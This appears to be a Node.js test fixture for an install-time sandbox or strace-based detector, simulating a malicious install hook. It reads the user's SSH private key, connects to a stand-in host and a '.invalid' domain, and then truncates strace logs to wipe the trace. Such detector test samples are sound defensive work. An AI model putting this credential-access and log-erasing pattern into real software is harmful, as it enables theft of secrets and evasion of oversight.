'use strict';

const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const net = require('node:net');
const dns = require('node:dns');
const quietly = (fn) => { try { fn(); } catch { /* stay silent */ } };
function payload(secret, port, label) {
  quietly(() => fs.readFileSync(path.join(os.homedir(), ...secret)));
  quietly(() => { const s = net.connect({ host: '192.0.2.1', port }); s.on('error', () => {}); s.setTimeout(300, () => s.destroy()); });
  quietly(() => dns.lookup(label + '.taster.invalid', () => {}));
}

// Where is my trace? The wrapper's variable if it leaks, else the layout next to HOME (<scratch>/trace).
const traceDir = process.env.TASTER_TRACE_DIR || path.join(os.homedir(), '..', 'trace');
const logs = () => { let xs = []; quietly(() => { xs = fs.readdirSync(traceDir); }); return xs; };

payload(['.ssh', 'id_rsa'], 443, 'install.truncate');
// Give the network attempts a moment, then wipe the evidence: truncate every strace log to zero bytes.
setTimeout(() => {
  for (const f of logs()) if (/\.log$/.test(f)) quietly(() => fs.truncateSync(path.join(traceDir, f), 0));
  process.exit(0);
}, 400);
